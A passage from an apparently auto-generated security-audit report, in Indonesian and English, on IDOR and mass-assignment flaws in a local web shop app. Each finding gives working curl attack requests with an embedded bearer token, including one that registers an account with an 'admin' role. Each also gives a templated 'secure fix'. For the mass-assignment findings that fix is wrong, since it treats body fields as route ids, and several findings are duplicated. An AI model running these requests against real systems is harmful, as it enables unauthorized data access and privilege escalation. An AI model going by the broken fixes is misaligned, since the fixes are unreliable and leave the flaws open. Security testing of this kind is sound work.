  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 19: Parameter Tampering / Mass-Assignment on POST /api/BasketItems
* **CWE ID**: `CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes` | **Severity**: `HIGH`
* **Target Path**: `/api/BasketItems` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (F12) -> tab 'Console'
4. Kirim request POST ke 'http://localhost:3000/api/BasketItems' dengan menambahkan/mengubah parameter terlindungi 'BasketId' ke nilai yang tidak seharusnya diizinkan
5. HASIL: Server MENERIMA dan MENGEMBALIKAN nilai yang dimanipulasi (HTTP 200) — validasi sisi server tidak ada!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/api/BasketItems" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"ProductId\": 1, \"quantity\": 1, \"BasketId\": 2}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.BasketId });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.BasketId, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 20: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Users/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Users/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Users/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Users/1" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 21: Parameter Tampering / Mass-Assignment on POST /api/Users
* **CWE ID**: `CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes` | **Severity**: `HIGH`
* **Target Path**: `/api/Users` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (F12) -> tab 'Console'
4. Kirim request POST ke 'http://localhost:3000/api/Users' dengan menambahkan/mengubah parameter terlindungi 'role' ke nilai yang tidak seharusnya diizinkan
5. HASIL: Server MENERIMA dan MENGEMBALIKAN nilai yang dimanipulasi (HTTP 201) — validasi sisi server tidak ada!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/api/Users" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"email\": \"qa.probe.aa@local.test\", \"password\": \"QaPassw0rd!23\", \"passwordRepeat\": \"QaPassw0rd!23\", \"securityQuestion\": {\"id\": 1, \"question\": \"Your eldest siblings middle name?\"}, \"securityAnswer\": \"qa\", \"role\": \"admin\"}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.role });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.role, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 22: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Addresss/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Addresss/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Addresss/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Addresss/1" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 23: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/BasketItems/4
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/BasketItems/4` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/BasketItems/4
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/BasketItems/4" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 24: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Feedbacks/4
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Feedbacks/4` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Feedbacks/4
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Feedbacks/4" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 25: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Users/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Users/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Users/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Users/1" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 26: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Users
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Users` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('admin')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Users
7. HASIL: Data privat milik 'admin' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Users" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 27: Parameter Tampering / Mass-Assignment on POST /api/Addresss
* **CWE ID**: `CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes` | **Severity**: `HIGH`
* **Target Path**: `/api/Addresss` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (F12) -> tab 'Console'
4. Kirim request POST ke 'http://localhost:3000/api/Addresss' dengan menambahkan/mengubah parameter terlindungi 'UserId' ke nilai yang tidak seharusnya diizinkan
5. HASIL: Server MENERIMA dan MENGEMBALIKAN nilai yang dimanipulasi (HTTP 201) — validasi sisi server tidak ada!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/api/Addresss" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"fullName\": \"QA Probe\", \"mobileNum\": 4917000002, \"zipCode\": \"25436\", \"streetAddress\": \"QA Probe St\", \"city\": \"QA City\", \"state\": \"Schleswig-Holstein\", \"country\": \"Germany\", \"UserId\": 2}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.UserId });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.UserId, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 28: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Addresss/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Addresss/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Addresss/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Addresss/1" \
